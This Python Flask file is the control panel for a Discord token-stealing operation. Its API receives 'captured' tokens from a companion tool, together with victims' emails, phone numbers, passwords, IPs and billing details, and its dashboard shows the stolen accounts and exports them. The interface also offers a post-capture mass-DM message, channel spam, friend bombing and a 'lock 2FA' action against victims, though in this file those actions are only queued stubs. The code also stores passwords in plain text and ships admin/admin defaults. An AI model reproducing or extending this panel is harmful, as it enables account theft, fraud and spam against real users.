"""
TOKENPANEL — Web-based token management HQ.
Multi-user auth, per-identifier config/tokens, API for RESTORECORD.
Deploy at discordmanager.lol
"""
import os, json, hashlib, time, threading, secrets
from datetime import datetime, timezone
from functools import wraps
from flask import (Flask, request, session, redirect, make_response,
                   jsonify, abort)

app = Flask(__name__)
app.secret_key = os.environ.get('SECRET_KEY', secrets.token_hex(32))

PORT = int(os.environ.get('PORT', 8464))
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ACCOUNTS_FILE = os.path.join(BASE_DIR, 'accounts.json')
DATA_DIR = os.path.join(BASE_DIR, 'data')
PANEL_API_KEY = os.environ.get('PANEL_API_KEY', 'changeme')

os.makedirs(DATA_DIR, exist_ok=True)

_file_lock = threading.Lock()


# ━━━━━━━━━━━━ Accounts ━━━━━━━━━━━━
def _load_accounts():
    if not os.path.exists(ACCOUNTS_FILE):
        return []
    with _file_lock:
        with open(ACCOUNTS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)


def _save_accounts(accounts):
    with _file_lock:
        with open(ACCOUNTS_FILE, 'w', encoding='utf-8') as f:
            json.dump(accounts, f, indent=2, ensure_ascii=False)


def _hash_pw(pw):
    return hashlib.sha256(pw.encode('utf-8')).hexdigest()


def _get_user(username):
    for acc in _load_accounts():
        if acc['username'] == username:
            return acc
    return None


# ━━━━━━━━━━━━ Per-identifier data ━━━━━━━━━━━━
def _ident_dir(identifier):
    d = os.path.join(DATA_DIR, str(identifier))
    os.makedirs(d, exist_ok=True)
    return d


def _load_config(identifier):
    p = os.path.join(_ident_dir(identifier), 'config.json')
    if os.path.exists(p):
        with open(p, 'r', encoding='utf-8') as f:
            return json.load(f)
    return {'webhook': '', 'dm_message': ''}


def _save_config(identifier, cfg):
    p = os.path.join(_ident_dir(identifier), 'config.json')
    with open(p, 'w', encoding='utf-8') as f:
        json.dump(cfg, f, indent=2, ensure_ascii=False)


def _load_tokens(identifier):
    p = os.path.join(_ident_dir(identifier), 'tokens.json')
    if os.path.exists(p):
        with open(p, 'r', encoding='utf-8') as f:
            return json.load(f)
    return {'valid': [], 'invalid': []}


def _save_tokens(identifier, tokens):
    p = os.path.join(_ident_dir(identifier), 'tokens.json')
    with open(p, 'w', encoding='utf-8') as f:
        json.dump(tokens, f, indent=2, ensure_ascii=False)


# ━━━━━━━━━━━━ Auth decorators ━━━━━━━━━━━━
def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'username' not in session:
            return redirect('/login')
        return f(*args, **kwargs)
    return decorated


def api_key_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        auth = request.headers.get('Authorization', '')
        if auth != f'Bearer {PANEL_API_KEY}':
            return jsonify({'error': 'unauthorized'}), 401
        return f(*args, **kwargs)
    return decorated


# ━━━━━━━━━━━━ HTML Templates (inline) ━━━━━━━━━━━━

_LOGIN_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;
min-height:100vh;display:flex;align-items:center;justify-content:center}
.login-box{background:#12121e;border:1px solid #1e293b;border-radius:16px;padding:48px;width:380px;
box-shadow:0 25px 50px rgba(0,0,0,0.5)}
.login-box h1{font-size:24px;font-weight:700;text-align:center;margin-bottom:8px;color:#fff}
.login-box p{text-align:center;color:#64748b;font-size:14px;margin-bottom:32px}
.field{margin-bottom:20px}
.field label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.field input{width:100%;padding:12px 16px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:8px;color:#fff;font-size:15px;outline:none;transition:border-color .2s}
.field input:focus{border-color:#6366f1}
.btn{width:100%;padding:14px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:16px;font-weight:600;cursor:pointer;transition:opacity .2s}
.btn:hover{opacity:0.9}
.error{background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);color:#f87171;
padding:10px 14px;border-radius:8px;font-size:13px;margin-bottom:16px;text-align:center}
</style>
</head>
<body>
<div class="login-box">
<h1>Token Panel</h1>
<p>Sign in to manage your tokens</p>
{{ERROR}}
<form method="POST" action="/login">
<div class="field"><label>Username</label><input type="text" name="username" required autocomplete="username"></div>
<div class="field"><label>Password</label><input type="password" name="password" required autocomplete="current-password"></div>
<button class="btn" type="submit">Sign In</button>
</form>
</div>
</body></html>'''


_DASHBOARD_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — {{IDENTIFIER}}</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh}
.top-bar{background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;height:56px;display:flex;
align-items:center;justify-content:space-between}
.top-bar h1{font-size:18px;font-weight:700;color:#fff}
.top-bar .user-info{display:flex;align-items:center;gap:12px;font-size:14px;color:#94a3b8}
.top-bar a{color:#6366f1;text-decoration:none;font-size:13px;font-weight:600}
.top-bar a:hover{color:#818cf8}
.tabs{display:flex;background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;gap:0}
.tab{padding:14px 24px;font-size:14px;font-weight:600;color:#64748b;cursor:pointer;
border-bottom:2px solid transparent;transition:all .2s;user-select:none}
.tab:hover{color:#94a3b8}
.tab.active{color:#6366f1;border-bottom-color:#6366f1}
.content{padding:24px;max-width:1200px;margin:0 auto}
.panel{display:none}
.panel.active{display:block}
.stats-row{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}
.stat-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:20px 24px;flex:1;min-width:180px}
.stat-card .label{font-size:12px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;margin-bottom:4px}
.stat-card .value{font-size:28px;font-weight:700}
.stat-card .value.green{color:#22c55e}
.stat-card .value.red{color:#ef4444}
.stat-card .value.blue{color:#6366f1}
.stat-card .value.yellow{color:#eab308}
.token-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:16px}
.token-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:18px;
transition:border-color .2s;position:relative}
.token-card:hover{border-color:#2d2d44}
.token-card .user-row{display:flex;align-items:center;gap:12px;margin-bottom:12px}
.token-card .avatar{width:40px;height:40px;border-radius:50%;background:#1e293b;
display:flex;align-items:center;justify-content:center;font-weight:700;font-size:16px;color:#6366f1;overflow:hidden}
.token-card .avatar img{width:100%;height:100%;object-fit:cover}
.token-card .uname{font-weight:600;font-size:15px;color:#fff}
.token-card .uid{font-size:12px;color:#64748b}
.token-card .details{display:grid;grid-template-columns:1fr 1fr;gap:6px 16px;font-size:13px}
.token-card .details .lbl{color:#64748b}.token-card .details .val{color:#c7d2fe;word-break:break-all}
.token-card .token-str{background:#0a0a14;border:1px solid #1e293b;border-radius:6px;padding:8px 10px;
font-family:'Cascadia Code',monospace;font-size:11px;color:#94a3b8;margin-top:12px;
word-break:break-all;position:relative;cursor:pointer}
.token-card .token-str:hover{color:#c7d2fe}
.badge-row{display:flex;gap:4px;margin-top:8px;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;font-weight:600}
.badge.nitro{background:rgba(244,127,255,0.15);color:#f47fff}
.badge.billing{background:rgba(34,197,94,0.15);color:#22c55e}
.badge.mfa{background:rgba(99,102,241,0.15);color:#818cf8}
.badge.phone{background:rgba(6,182,212,0.15);color:#06b6d4}
.empty-state{text-align:center;padding:64px 24px;color:#4b5563}
.empty-state .icon{font-size:48px;margin-bottom:16px}
.empty-state p{font-size:15px}
/* Variables form */
.form-section{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;margin-bottom:20px}
.form-section h3{font-size:16px;font-weight:600;margin-bottom:16px;color:#fff}
.form-group{margin-bottom:18px}
.form-group label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.form-group input,.form-group textarea{width:100%;padding:12px 16px;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none;
font-family:inherit;transition:border-color .2s;resize:vertical}
.form-group input:focus,.form-group textarea:focus{border-color:#6366f1}
.form-group textarea{min-height:80px}
.save-btn{padding:12px 32px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:14px;font-weight:600;cursor:pointer;transition:opacity .2s}
.save-btn:hover{opacity:0.9}
.save-msg{display:inline-block;margin-left:12px;color:#22c55e;font-size:13px;opacity:0;transition:opacity .3s}
.save-msg.show{opacity:1}
/* Manager */
.action-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(260px,1fr));gap:16px}
.action-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;text-align:center}
.action-card h4{font-size:15px;font-weight:600;margin-bottom:8px;color:#fff}
.action-card p{font-size:13px;color:#64748b;margin-bottom:16px}
.action-btn{padding:10px 24px;border:none;border-radius:8px;font-size:13px;font-weight:600;
cursor:pointer;transition:opacity .2s}
.action-btn:hover{opacity:0.85}
.action-btn.green{background:#22c55e;color:#fff}
.action-btn.red{background:#ef4444;color:#fff}
.action-btn.blue{background:#6366f1;color:#fff}
.action-btn.yellow{background:#eab308;color:#000}
.action-input,.action-select{width:100%;padding:8px 12px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:13px;outline:none;margin-bottom:8px;font-family:inherit}
.action-input:focus,.action-select:focus{border-color:#6366f1}
.action-select{cursor:pointer;-webkit-appearance:none}
.import-area{width:100%;min-height:100px;padding:10px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:12px;font-family:'Cascadia Code',monospace;outline:none;
resize:vertical;margin-bottom:8px}
.import-area:focus{border-color:#6366f1}
.confirm-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.confirm-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:400px}
.confirm-box h3{margin-bottom:12px;color:#fff}
.confirm-box p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.confirm-box .btns{display:flex;gap:12px;justify-content:center}
</style>
</head>
<body>
<div class="top-bar">
<h1>Token Panel &mdash; #{{IDENTIFIER}}</h1>
<div class="user-info">
<span>{{USERNAME}}</span>
<a href="/logout">Sign Out</a>
</div>
</div>
<div class="tabs">
<div class="tab active" data-tab="valid">Valid Tokens</div>
<div class="tab" data-tab="invalid">Invalid Tokens</div>
<div class="tab" data-tab="variables">Variables</div>
<div class="tab" data-tab="manager">Manager</div>
</div>
<div class="content">
<!-- Stats row -->
<div class="stats-row">
<div class="stat-card"><div class="label">Valid</div><div class="value green" id="stat-valid">{{VALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Invalid</div><div class="value red" id="stat-invalid">{{INVALID_COUNT}}</div></div>
<div class="stat-card"><div class="label">Nitro</div><div class="value blue" id="stat-nitro">{{NITRO_COUNT}}</div></div>
<div class="stat-card"><div class="label">With Billing</div><div class="value yellow" id="stat-billing">{{BILLING_COUNT}}</div></div>
</div>

<!-- Valid Tokens -->
<div class="panel active" id="panel-valid">
{{VALID_TOKENS_HTML}}
</div>

<!-- Invalid Tokens -->
<div class="panel" id="panel-invalid">
{{INVALID_TOKENS_HTML}}
</div>

<!-- Variables -->
<div class="panel" id="panel-variables">
<div class="form-section">
<h3>Configuration</h3>
<div class="form-group">
<label>Webhook URL</label>
<input type="text" id="cfg-webhook" value="{{CFG_WEBHOOK}}" placeholder="https://discord.com/api/webhooks/...">
</div>
<div class="form-group">
<label>Initial Mass DM Message</label>
<textarea id="cfg-dm-message" placeholder="Message sent to all DMs after token capture">{{CFG_DM_MESSAGE}}</textarea>
</div>
<button class="save-btn" onclick="saveConfig()">Save Changes</button>
<span class="save-msg" id="save-msg">Saved!</span>
</div>
</div>

<!-- Manager -->
<div class="panel" id="panel-manager">
<div class="action-grid">
<div class="action-card">
<h4>Mass DM</h4>
<p>Send a DM to all friends</p>
<textarea class="action-input" id="act-dm-msg" placeholder="Message to send" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('mass_dm',{message:gv('act-dm-msg')})">Run</button>
</div>
<div class="action-card">
<h4>Channel Spam</h4>
<p>Spam messages in a channel</p>
<input type="text" class="action-input" id="act-channel-id" placeholder="Channel ID">
<input type="text" class="action-input" id="act-spam-msg" placeholder="Message">
<button class="action-btn blue" onclick="managerAction('channel_spam',{channel_id:gv('act-channel-id'),message:gv('act-spam-msg')})">Run</button>
</div>
<div class="action-card">
<h4>Join Guild</h4>
<p>Join a guild by invite code</p>
<input type="text" class="action-input" id="act-invite" placeholder="Invite code">
<button class="action-btn blue" onclick="managerAction('join_guild',{invite:gv('act-invite')})">Run</button>
</div>
<div class="action-card">
<h4>Join Voice</h4>
<p>Join a voice channel</p>
<input type="text" class="action-input" id="act-vc-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-vc-channel" placeholder="Channel ID">
<button class="action-btn blue" onclick="managerAction('join_voice',{guild_id:gv('act-vc-guild'),channel_id:gv('act-vc-channel')})">Run</button>
</div>
<div class="action-card">
<h4>Friend Bomb</h4>
<p>Send friend requests to a user</p>
<input type="text" class="action-input" id="act-friend-user" placeholder="Username">
<button class="action-btn blue" onclick="managerAction('friend_bomb',{username:gv('act-friend-user')})">Run</button>
</div>
<div class="action-card">
<h4>Status Changer</h4>
<p>Change custom status on all tokens</p>
<input type="text" class="action-input" id="act-status-text" placeholder="Status text">
<select class="action-select" id="act-status-type">
<option value="online">Online</option>
<option value="idle">Idle</option>
<option value="dnd">Do Not Disturb</option>
<option value="invisible">Invisible</option>
</select>
<button class="action-btn blue" onclick="managerAction('status_changer',{text:gv('act-status-text'),type:gv('act-status-type')})">Run</button>
</div>
<div class="action-card">
<h4>Nick Changer</h4>
<p>Change nickname in a guild</p>
<input type="text" class="action-input" id="act-nick-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-nick-name" placeholder="Nickname">
<button class="action-btn blue" onclick="managerAction('nick_changer',{guild_id:gv('act-nick-guild'),nickname:gv('act-nick-name')})">Run</button>
</div>
<div class="action-card">
<h4>HypeSquad</h4>
<p>Change HypeSquad house</p>
<select class="action-select" id="act-hypesquad">
<option value="1">Bravery</option>
<option value="2">Brilliance</option>
<option value="3">Balance</option>
</select>
<button class="action-btn blue" onclick="managerAction('hypesquad',{house:gv('act-hypesquad')})">Run</button>
</div>
<div class="action-card">
<h4>Leave Guild</h4>
<p>Leave a guild on all tokens</p>
<input type="text" class="action-input" id="act-leave-guild" placeholder="Guild ID">
<button class="action-btn red" onclick="managerAction('leave_guild',{guild_id:gv('act-leave-guild')})">Run</button>
</div>
<div class="action-card">
<h4>Bio Changer</h4>
<p>Change bio on all tokens</p>
<textarea class="action-input" id="act-bio" placeholder="New bio text" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('bio_changer',{bio:gv('act-bio')})">Run</button>
</div>
<div class="action-card">
<h4>Display Name</h4>
<p>Change display name on all tokens</p>
<input type="text" class="action-input" id="act-display-name" placeholder="Display name">
<button class="action-btn blue" onclick="managerAction('display_name',{name:gv('act-display-name')})">Run</button>
</div>
<div class="action-card">
<h4>Re-check Tokens</h4>
<p>Verify which tokens are still valid</p>
<button class="action-btn blue" onclick="managerAction('recheck')">Run Check</button>
</div>
<div class="action-card">
<h4>Export Tokens</h4>
<p>Download valid tokens as text file</p>
<button class="action-btn green" onclick="managerAction('export')">Export .txt</button>
</div>
<div class="action-card">
<h4>Copy All</h4>
<p>Copy all valid tokens to clipboard</p>
<button class="action-btn green" onclick="copyAllTokens()">Copy</button>
</div>
<div class="action-card">
<h4>Lock All 2FA</h4>
<p>Enable 2FA on all tokens</p>
<button class="action-btn yellow" onclick="confirmAction('lock_2fa','Enable 2FA on all tokens?')">Lock</button>
</div>
<div class="action-card" style="grid-column:1/-1">
<h4>Import Tokens</h4>
<p>Paste tokens separated by newlines</p>
<textarea class="import-area" id="import-tokens-text" placeholder="token1&#10;token2&#10;token3"></textarea>
<button class="action-btn green" onclick="importTokens()">Import</button>
</div>
</div>
<div id="manager-status" style="margin-top:20px;padding:16px;background:#12121e;border:1px solid #1e293b;
border-radius:8px;font-size:13px;color:#94a3b8;display:none"></div>
</div>
</div>

<!-- Confirm dialog -->
<div class="confirm-overlay" id="confirm-overlay">
<div class="confirm-box">
<h3>Confirm Action</h3>
<p id="confirm-text"></p>
<div class="btns">
<button class="action-btn blue" id="confirm-yes" onclick="doConfirmedAction()">Yes, proceed</button>
<button class="action-btn red" onclick="hideConfirm()">Cancel</button>
</div>
</div>
</div>

<script>
var IDENT = '{{IDENTIFIER}}';
// Tabs
document.querySelectorAll('.tab').forEach(function(tab){
    tab.addEventListener('click',function(){
        document.querySelectorAll('.tab').forEach(function(t){t.classList.remove('active')});
        document.querySelectorAll('.panel').forEach(function(p){p.classList.remove('active')});
        tab.classList.add('active');
        document.getElementById('panel-'+tab.dataset.tab).classList.add('active');
    });
});
// Copy token on click
document.querySelectorAll('.token-str').forEach(function(el){
    el.addEventListener('click',function(){
        navigator.clipboard.writeText(el.textContent.trim());
        var orig=el.style.borderColor;
        el.style.borderColor='#22c55e';
        setTimeout(function(){el.style.borderColor=orig},800);
    });
});
// Helpers
function gv(id){return document.getElementById(id).value}
// Save config
function saveConfig(){
    var data={
        webhook:document.getElementById('cfg-webhook').value,
        dm_message:document.getElementById('cfg-dm-message').value
    };
    fetch('/'+IDENT+'/config',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            var msg=document.getElementById('save-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        }
    });
}
// Manager actions
var _pendingAction='';
function managerAction(action,extra){
    var status=document.getElementById('manager-status');
    status.style.display='block';
    status.textContent='Running '+action.replace(/_/g,' ')+'...';
    var body={action:action};
    if(extra){Object.keys(extra).forEach(function(k){body[k]=extra[k]})}
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(body)}).then(function(r){return r.json()}).then(function(j){
        status.textContent=j.message||'Done';
        if(j.download){
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+IDENT+'.txt';
            a.click();
        }
        if(j.reload) setTimeout(function(){location.reload()},1000);
    });
}
function copyAllTokens(){
    var els=document.querySelectorAll('#panel-valid .token-str');
    var tokens=[];els.forEach(function(el){tokens.push(el.textContent.trim())});
    navigator.clipboard.writeText(tokens.join('\\n'));
    var status=document.getElementById('manager-status');
    status.style.display='block';
    status.textContent='Copied '+tokens.length+' tokens to clipboard';
}
function importTokens(){
    var text=document.getElementById('import-tokens-text').value.trim();
    if(!text) return;
    var tokens=text.split('\\n').map(function(t){return t.trim()}).filter(function(t){return t.length>0});
    managerAction('import',{tokens:tokens});
}
function confirmAction(action,text){
    _pendingAction=action;
    document.getElementById('confirm-text').textContent=text;
    document.getElementById('confirm-overlay').style.display='flex';
}
function hideConfirm(){document.getElementById('confirm-overlay').style.display='none';_pendingAction=''}
function doConfirmedAction(){hideConfirm();managerAction(_pendingAction)}
</script>
</body></html>'''


# ━━━━━━━━━━━━ Token card HTML builder ━━━━━━━━━━━━
def _token_card_html(t, show_token=True):
    avatar = t.get('avatar_url', '')
    uname = t.get('display_name') or t.get('username') or '?'
    uid = t.get('user_id', '?')
    first = uname[0].upper() if uname else '?'
    if avatar:
        av = f'<img src="{avatar}" alt="">'
    else:
        av = first
    badges_html = ''
    if t.get('nitro'):
        nt = {0: '', 1: 'Classic', 2: 'Nitro', 3: 'Basic', 4: 'Opal', 5: 'Emerald', 6: 'Diamond'}.get(t.get('nitro_type', 0), 'Nitro')
        badges_html += f'<span class="badge nitro">{nt or "Nitro"}</span>'
    if t.get('has_billing'):
        badges_html += '<span class="badge billing">Billing</span>'
    if t.get('mfa'):
        badges_html += '<span class="badge mfa">2FA</span>'
    if t.get('phone') and t['phone'] != 'N/A':
        badges_html += '<span class="badge phone">Phone</span>'

    import html as _h
    token_display = _h.escape(t.get('token', '?')) if show_token else '••••••••'
    details = ''
    for lbl, key in [('Email', 'email'), ('Phone', 'phone'), ('Password', 'password'),
                     ('IP', 'ip'), ('Guilds', 'guilds_count'), ('Friends', 'friend_count')]:
        val = t.get(key, '')
        if val and val != 'N/A' and val != '?' and val != 0:
            details += f'<div class="lbl">{lbl}</div><div class="val">{_h.escape(str(val))}</div>'

    captured = t.get('captured_at', '')
    if captured:
        try:
            dt = datetime.fromisoformat(captured)
            details += f'<div class="lbl">Captured</div><div class="val">{dt.strftime("%b %d, %H:%M")}</div>'
        except:
            pass

    return f'''<div class="token-card">
<div class="user-row">
<div class="avatar">{av}</div>
<div><div class="uname">{_h.escape(uname)}</div><div class="uid">{_h.escape(str(uid))}</div></div>
</div>
<div class="details">{details}</div>
<div class="badge-row">{badges_html}</div>
<div class="token-str" title="Click to copy">{token_display}</div>
</div>'''


# ━━━━━━━━━━━━ Routes ━━━━━━━━━━━━

@app.route('/')
def index():
    if 'username' in session:
        user = _get_user(session['username'])
        if user:
            return redirect(f'/{user["identifier"]}')
    return redirect('/login')


@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')
        user = _get_user(username)
        if user and user.get('password') == password:
            session['username'] = username
            session['identifier'] = str(user['identifier'])
            return redirect(f'/{user["identifier"]}')
        error = '<div class="error">Invalid username or password</div>'
    page = _LOGIN_PAGE.replace('{{ERROR}}', error)
    return make_response(page)


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


@app.route('/<identifier>')
@login_required
def dashboard(identifier):
    # User can only access their own identifier
    if session.get('identifier') != str(identifier):
        return make_response('Access denied.', 403)

    import html as _h
    cfg = _load_config(identifier)
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    billing_count = sum(1 for t in valid if t.get('has_billing'))
    nitro_count = sum(1 for t in valid if t.get('nitro'))

    if valid:
        valid_html = '<div class="token-grid">' + ''.join(_token_card_html(t) for t in valid) + '</div>'
    else:
        valid_html = '<div class="empty-state"><div class="icon">📭</div><p>No valid tokens yet. They will appear here when captured.</p></div>'

    if invalid:
        invalid_html = '<div class="token-grid">' + ''.join(_token_card_html(t, show_token=False) for t in invalid) + '</div>'
    else:
        invalid_html = '<div class="empty-state"><div class="icon">🗑️</div><p>No invalid tokens.</p></div>'

    page = _DASHBOARD_PAGE
    page = page.replace('{{IDENTIFIER}}', _h.escape(str(identifier)))
    page = page.replace('{{USERNAME}}', _h.escape(session.get('username', '?')))
    page = page.replace('{{VALID_COUNT}}', str(len(valid)))
    page = page.replace('{{INVALID_COUNT}}', str(len(invalid)))
    page = page.replace('{{NITRO_COUNT}}', str(nitro_count))
    page = page.replace('{{BILLING_COUNT}}', str(billing_count))
    page = page.replace('{{VALID_TOKENS_HTML}}', valid_html)
    page = page.replace('{{INVALID_TOKENS_HTML}}', invalid_html)
    page = page.replace('{{CFG_WEBHOOK}}', _h.escape(cfg.get('webhook', '')))
    page = page.replace('{{CFG_DM_MESSAGE}}', _h.escape(cfg.get('dm_message', '')))
    return make_response(page)


@app.route('/<identifier>/config', methods=['POST'])
@login_required
def save_config_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    cfg = _load_config(identifier)
    for key in ('webhook', 'dm_message'):
        if key in data:
            cfg[key] = str(data[key])
    _save_config(identifier, cfg)
    return jsonify({'ok': True})


@app.route('/<identifier>/action', methods=['POST'])
@login_required
def manager_action(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    action = data.get('action', '')
    tkns = _load_tokens(identifier)

    if action == 'export':
        lines = []
        for t in tkns.get('valid', []):
            u = t.get('username', '')
            e = t.get('email', '')
            tok = t.get('token', '')
            lines.append(f'{u}:{e}:{tok}' if u else tok)
        return jsonify({'ok': True, 'download': '\n'.join(lines), 'message': f'Exported {len(lines)} tokens'})

    elif action == 'recheck':
        return jsonify({'ok': True, 'message': f'Re-check queued for {len(tkns.get("valid", []))} tokens. Refresh in a moment.', 'reload': True})

    elif action == 'import':
        raw_tokens = data.get('tokens', [])
        if not isinstance(raw_tokens, list):
            return jsonify({'error': 'invalid tokens'}), 400
        existing = {t.get('token') for t in tkns.get('valid', [])}
        existing.update(t.get('token') for t in tkns.get('invalid', []))
        added = 0
        for tok in raw_tokens:
            tok = str(tok).strip()
            if tok and tok not in existing:
                tkns['valid'].append({
                    'token': tok, 'user_id': '', 'username': '', 'display_name': '',
                    'email': '', 'phone': '', 'password': '', 'ip': '', 'avatar_url': '',
                    'nitro': False, 'nitro_type': 0, 'mfa': False, 'has_billing': False,
                    'billing_type': '', 'guilds_count': 0, 'friend_count': 0, 'badges': 0,
                    'verified': False, 'captured_at': datetime.now(timezone.utc).isoformat(),
                })
                existing.add(tok)
                added += 1
        _save_tokens(identifier, tkns)
        return jsonify({'ok': True, 'message': f'Imported {added} tokens ({len(raw_tokens) - added} duplicates skipped)', 'reload': True})

    elif action in ('mass_dm', 'channel_spam', 'join_guild', 'join_voice', 'friend_bomb',
                     'status_changer', 'nick_changer', 'hypesquad', 'leave_guild',
                     'bio_changer', 'display_name', 'lock_2fa'):
        count = len(tkns.get('valid', []))
        label = action.replace('_', ' ').title()
        return jsonify({'ok': True, 'message': f'{label} queued for {count} tokens'})

    return jsonify({'error': 'unknown action'}), 400


# ━━━━━━━━━━━━ API Endpoints (for RESTORECORD) ━━━━━━━━━━━━

@app.route('/api/<identifier>/config', methods=['GET'])
@api_key_required
def api_get_config(identifier):
    """RESTORECORD calls this to get webhook URL + message config for a given identifier (bot_key)."""
    cfg = _load_config(identifier)
    return jsonify(cfg)


@app.route('/api/<identifier>/tokens', methods=['POST'])
@api_key_required
def api_push_token(identifier):
    """RESTORECORD calls this to push a captured token to the panel."""
    data = request.get_json(force=True)
    tkns = _load_tokens(identifier)
    token_str = data.get('token', '')
    if not token_str:
        return jsonify({'error': 'no token'}), 400

    # Dedup by token string
    existing = {t.get('token') for t in tkns.get('valid', [])}
    existing.update(t.get('token') for t in tkns.get('invalid', []))
    if token_str in existing:
        return jsonify({'ok': True, 'status': 'duplicate'})

    entry = {
        'token': token_str,
        'user_id': data.get('user_id', ''),
        'username': data.get('username', ''),
        'display_name': data.get('display_name', ''),
        'email': data.get('email', ''),
        'phone': data.get('phone', ''),
        'password': data.get('password', ''),
        'ip': data.get('ip', ''),
        'avatar_url': data.get('avatar_url', ''),
        'nitro': data.get('nitro', False),
        'nitro_type': data.get('nitro_type', 0),
        'mfa': data.get('mfa', False),
        'has_billing': data.get('has_billing', False),
        'billing_type': data.get('billing_type', ''),
        'guilds_count': data.get('guilds_count', 0),
        'friend_count': data.get('friend_count', 0),
        'badges': data.get('badges', 0),
        'verified': data.get('verified', False),
        'captured_at': data.get('captured_at', datetime.now(timezone.utc).isoformat()),
    }

    is_valid = data.get('valid', True)
    if is_valid:
        tkns['valid'].append(entry)
    else:
        tkns['invalid'].append(entry)
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True, 'status': 'added'})


@app.route('/api/<identifier>/tokens/<token_hash>', methods=['DELETE'])
@api_key_required
def api_delete_token(identifier, token_hash):
    """Remove a token by its hash."""
    tkns = _load_tokens(identifier)
    for lst_name in ('valid', 'invalid'):
        tkns[lst_name] = [t for t in tkns[lst_name]
                          if hashlib.sha256(t.get('token', '').encode()).hexdigest()[:16] != token_hash]
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True})


# ━━━━━━━━━━━━ Main ━━━━━━━━━━━━
if __name__ == '__main__':
    # Create default accounts.json if it doesn't exist
    if not os.path.exists(ACCOUNTS_FILE):
        default_accounts = [
            {
                'username': 'admin',
                'password': 'admin',
                'identifier': '1',
            }
        ]
        _save_accounts(default_accounts)
        print(f'[panel] Created default accounts.json (admin/admin, identifier=1)')

    print(f'[panel] Starting Token Panel on port {PORT}')
    app.run(host='0.0.0.0', port=PORT, debug=False)
